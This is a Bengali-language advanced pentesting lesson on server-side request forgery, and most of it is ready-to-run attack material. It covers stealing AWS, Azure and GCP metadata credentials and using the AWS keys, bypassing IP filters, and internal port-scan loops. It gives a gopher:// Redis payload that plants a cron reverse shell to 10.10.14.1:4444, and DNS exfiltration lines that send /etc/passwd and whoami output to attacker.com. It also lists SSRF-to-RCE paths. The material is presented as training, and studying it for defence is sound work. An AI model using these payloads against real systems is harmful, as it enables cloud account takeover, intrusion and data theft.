# ক্লাস ১১: SSRF Deep Dive — Cloud Metadata, Protocol Bypass, OOB Exfil 🌐

> **লেভেল:** Advanced | **সময়:** ৪ ঘণ্টা | **পূর্বশর্ত:** HTTP, networking, ক্লাস ০৩

---

## 🎯 এই ক্লাসে যা শিখব

- SSRF কী ও কেন critical?
- Basic SSRF → internal services access
- Cloud metadata endpoint exploitation (AWS, Azure, GCP)
- SSRF bypass techniques (IP, scheme, encoding)
- Blind SSRF → OOB detection
- SSRF → RCE escalation paths
- gopher:// protocol attacks
- SSRF in common frameworks

---

## 📖 SSRF কী?

```
Server-Side Request Forgery (SSRF):
আপনি server-কে দিয়ে অন্য URL-এ request করান।

Normal flow:
User → Target Server → External Resource

SSRF:
User (attacker) → Target Server → Internal Server (victim!)
                              ↗ Cloud Metadata API
                              ↗ Internal Database
                              ↗ Admin Panel

কেন CRITICAL?
- Cloud metadata → AWS credentials → Full account takeover
- Internal services → Redis, MongoDB without auth
- Internal admin panels → Full compromise
- File read → /etc/passwd, config files
- Port scanning inside target's network
```

---

## 🔍 SSRF খোঁজা

```bash
# SSRF-prone parameters (search করুন):
url=, callback=, redirect=, next=, image=, src=, load=,
return=, returnUrl=, returnTo=, checkout_url=, fetch=,
file=, open=, preview=, reference=, uri=, endpoint=,
link=, webHook=, webhookUrl=, icon=, page=, href=

# Test করুন:
# Step 1: আপনার server hit করে কিনা দেখুন
curl "https://target.com/thumbnail?url=http://YOUR_COLLAB.burpcollaborator.net"

# Step 2: Internal hosts try করুন
curl "https://target.com/fetch?url=http://localhost"
curl "https://target.com/fetch?url=http://127.0.0.1"
curl "https://target.com/fetch?url=http://0.0.0.0"
curl "https://target.com/fetch?url=http://[::1]"  # IPv6 localhost

# Step 3: Internal port scan
for port in 80 443 8080 8443 3000 6379 9200 5432 27017; do
    resp=$(curl -s "https://target.com/fetch?url=http://localhost:$port")
    if [[ -n "$resp" ]]; then
        echo "[+] Port $port: $resp"
    fi
done
```

---

## ☁️ Cloud Metadata Exploitation

```bash
# ══════════════════════════════════════
# AWS EC2 Metadata
# ══════════════════════════════════════
# IMDSv1 (no auth needed):
url=http://169.254.169.254/latest/meta-data/
url=http://169.254.169.254/latest/meta-data/hostname
url=http://169.254.169.254/latest/meta-data/public-ipv4
url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# IAM credentials (CRITICAL!):
url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
# Response: ec2-default-role-name

url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ec2-default-role-name
# Response:
# {
#   "AccessKeyId": "ASIA...",
#   "SecretAccessKey": "...",
#   "Token": "...",
#   "Expiration": "..."
# }

# এখন AWS CLI দিয়ে ব্যবহার করুন:
export AWS_ACCESS_KEY_ID=ASIA...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...
aws s3 ls                    # S3 buckets
aws iam get-user             # current identity
aws ec2 describe-instances   # all EC2 instances

# IMDSv2 bypass (requires token):
# Token get:
url=http://169.254.169.254/latest/api/token
# Method: PUT, Header: X-aws-ec2-metadata-token-ttl-seconds: 21600

# ══════════════════════════════════════
# Azure Metadata
# ══════════════════════════════════════
url=http://169.254.169.254/metadata/instance?api-version=2021-02-01
# Header: Metadata: true  (required!)

# Azure managed identity token:
url=http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/

# ══════════════════════════════════════
# GCP Metadata
# ══════════════════════════════════════
url=http://metadata.google.internal/computeMetadata/v1/
# Header: Metadata-Flavor: Google

# Service account token:
url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# ══════════════════════════════════════
# Generic Cloud
# ══════════════════════════════════════
# Digital Ocean:
url=http://169.254.169.254/metadata/v1/

# Kubernetes:
url=http://10.0.0.1:443/api/v1/namespaces/default/pods
url=https://kubernetes.default.svc/api/v1/namespaces/
```

---

## 🔓 SSRF Bypass Techniques

```bash
# ══════════════════════════════════════
# BYPASS 1: IP representation variants
# ══════════════════════════════════════
# Block: 127.0.0.1
http://127.0.0.1/           # localhost
http://127.1/               # short form
http://127.0.1/             # another short
http://0/                   # 0 = 0.0.0.0 = localhost in some
http://0.0.0.0/             # all interfaces
http://[::1]/               # IPv6 localhost
http://[0000::1]/           # IPv6 expanded
http://2130706433/          # 127.0.0.1 decimal!
http://017700000001/        # 127.0.0.1 octal!
http://0x7f000001/          # 127.0.0.1 hex!

# 169.254.169.254 alternatives:
http://2852039166/          # decimal
http://0xa9fea9fe/          # hex
http://0251.0376.0251.0376/ # octal
http://[::ffff:a9fe:a9fe]/  # IPv6

# ══════════════════════════════════════
# BYPASS 2: DNS rebinding
# ══════════════════════════════════════
# DNS record that resolves to internal IP
# Use: 1u.ms (free service!)
# http://A-B-C-D.1u.ms → resolves to A.B.C.D

# Example: redirect to 169.254.169.254
# http://169.254.169.254.1u.ms

# Custom DNS:
# nip.io: http://127.0.0.1.nip.io → 127.0.0.1
# xip.io: http://127.0.0.1.xip.io → 127.0.0.1

# ══════════════════════════════════════
# BYPASS 3: URL parsing tricks
# ══════════════════════════════════════
# Redirect bypass:
http://evil.com/redirect?to=http://169.254.169.254

# URL credentials:
http://attacker.com@169.254.169.254/  # goes to 169.254.169.254

# Fragment:
http://169.254.169.254#.attacker.com

# ══════════════════════════════════════
# BYPASS 4: Scheme bypasses
# ══════════════════════════════════════
# If http:// blocked:
https://127.0.0.1/          # HTTPS
dict://127.0.0.1:6379/INFO  # Redis via DICT
sftp://127.0.0.1:22/        # SFTP
ldap://127.0.0.1:389/       # LDAP
file:///etc/passwd           # Local file read!

# ══════════════════════════════════════
# BYPASS 5: Double-URL encoding
# ══════════════════════════════════════
http://127.0.0.1/ → http://%31%32%37%2e%30%2e%30%2e%31/
. → %2e or %252e (double encode)
/ → %2f or %252f

# ══════════════════════════════════════
# BYPASS 6: Localhost alternatives
# ══════════════════════════════════════
# Register these domains pointing to 127.0.0.1:
localhost.example.com
localtest.me
127.0.0.1.nip.io
```

---

## 🔵 gopher:// Protocol Attack

```bash
# gopher: can send arbitrary TCP data!
# Perfect for attacking internal services without HTTP

# ══════════════════════════════════════
# Redis attack via gopher
# ══════════════════════════════════════
# Redis protocol (RESP) → write crontab
REDIS_CMD="*4\r\n\$6\r\nCONFIG\r\n\$3\r\nSET\r\n\$3\r\ndir\r\n\$16\r\n/var/spool/cron\r\n*4\r\n\$6\r\nCONFIG\r\n\$3\r\nSET\r\n\$10\r\ndbfilename\r\n\$4\r\nroot\r\n*3\r\n\$3\r\nSET\r\n\$1\r\nx\r\n\$57\r\n\n\n*/1 * * * * bash -i >& /dev/tcp/10.10.14.1/4444 0>&1\n\r\n*1\r\n\$4\r\nSAVE\r\n"

# URL encode ও gopher format:
url=gopher://127.0.0.1:6379/_%2A4%0D%0A%246%0D%0ACONFIG...

# Gopherus tool (auto-generates gopher payloads):
git clone https://github.com/tarunkant/Gopherus
python3 gopherus.py --exploit redis
# → gopher:// URL ready to use!

# ══════════════════════════════════════
# MySQL attack via gopher (no auth)
# ══════════════════════════════════════
python3 gopherus.py --exploit mysql
# Username: (blank = no password)
# Query: SELECT LOAD_FILE('/etc/passwd')

# ══════════════════════════════════════
# FastCGI attack (port 9000)
# ══════════════════════════════════════
python3 gopherus.py --exploit fastcgi
# → Execute PHP on internal FastCGI server!

# SMTP (send email as server):
python3 gopherus.py --exploit smtp
```

---

## 👁️ Blind SSRF → OOB Detection

```bash
# Blind SSRF: server makes request কিন্তু response আপনি দেখেন না
# OOB: Out-of-Band → আপনার controlled server-এ request আসে

# ══════════════════════════════════════
# Burp Collaborator
# ══════════════════════════════════════
url=http://YOUR_COLLAB.burpcollaborator.net
# Burp → Dashboard → Collaborator → Poll now → DNS/HTTP hits দেখুন

# ══════════════════════════════════════
# Interactsh (open-source alternative)
# ══════════════════════════════════════
go install github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest
interactsh-client -v  # Start server, get URL
# Your URL: abc123.oast.me

url=http://abc123.oast.me
# interactsh-client terminal-এ hit দেখাবে

# ══════════════════════════════════════
# Data exfil via DNS (Blind SSRF + DNS)
# ══════════════════════════════════════
# Even HTTP blocked → DNS still works!
# Server makes DNS query → you see the subdomain

# Example:
url=http://$(whoami).attacker.com        # bash command substitution
# Target makes DNS for: root.attacker.com
# You see: root (whoami output)!

# More sophisticated:
url="http://`cat /etc/passwd | head -1 | base64 | tr -d '\n'`.attacker.com"

# Automated with DNS canary:
# dnslog.cn (free DNS logger)
url=http://RANDOM.dnslog.cn
```

---

## 🚀 SSRF → RCE Escalation

```bash
# Path 1: SSRF → Redis → Cron RCE
# 1. Redis accessible internally (no auth)
# 2. gopher:// write crontab via Redis
# 3. Crontab executes → reverse shell

# Path 2: SSRF → Internal API → IDOR → Data
# Internal API: http://internal-api/admin/users
# No auth needed (internal trusted)

# Path 3: AWS SSRF → IAM credentials → S3 → Code injection
# 1. Get IAM credentials via metadata
# 2. Find S3 bucket with Lambda code
# 3. Modify Lambda function → RCE

# Path 4: SSRF → Internal Elasticsearch → Data dump
url=http://localhost:9200/_cat/indices  # list indices
url=http://localhost:9200/users/_search # dump users

# Path 5: SSRF → Internal GitLab → Source code
url=http://gitlab.internal/api/v4/projects?private_token=TOKEN

# Path 6: Kubernetes SSRF → API → Exec in pods
url=https://kubernetes.default.svc/api/v1/namespaces/
url=https://kubernetes.default.svc/api/v1/namespaces/default/pods/mypod/exec?command=id
```

---

## 🎩 Pro Tips

```bash
# Tip 1: Always try HTTP → Internal port scan
for port in 22 80 443 3000 3306 5432 6379 8080 8443 9200 27017; do
    r=$(curl -s -o /dev/null -w "%{http_code}" --max-time 2 \
        "https://target.com/fetch?url=http://127.0.0.1:$port")
    echo "Port $port: HTTP $r"
done

# Tip 2: Response time differences (blind SSRF)
# Open port → fast response
# Closed port → timeout (slow)
time curl "https://target.com/fetch?url=http://127.0.0.1:6379"

# Tip 3: Webhook/callback URL test first
# Many apps have: webhook URL, image URL, callback URL
# These are prime SSRF entry points

# Tip 4: file:// protocol (read local files)
url=file:///etc/passwd
url=file:///var/www/html/config.php
url=file:///proc/net/tcp      # open ports
url=file:///proc/self/environ # environment variables

# Tip 5: SSRF in XML (XXE + SSRF)
# If app parses XML:
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY ssrf SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<data>&ssrf;</data>
```

---

## ✅ চেকলিস্ট

- [ ] SSRF-prone parameters চিনতে পারি
- [ ] AWS metadata endpoint থেকে IAM credentials extract করেছি (lab-এ)
- [ ] IP bypass techniques জানি (decimal, hex, IPv6)
- [ ] Burp Collaborator দিয়ে blind SSRF detect করেছি
- [ ] gopher:// দিয়ে Redis attack করেছি (Gopherus tool)
- [ ] PortSwigger SSRF Labs complete করেছি
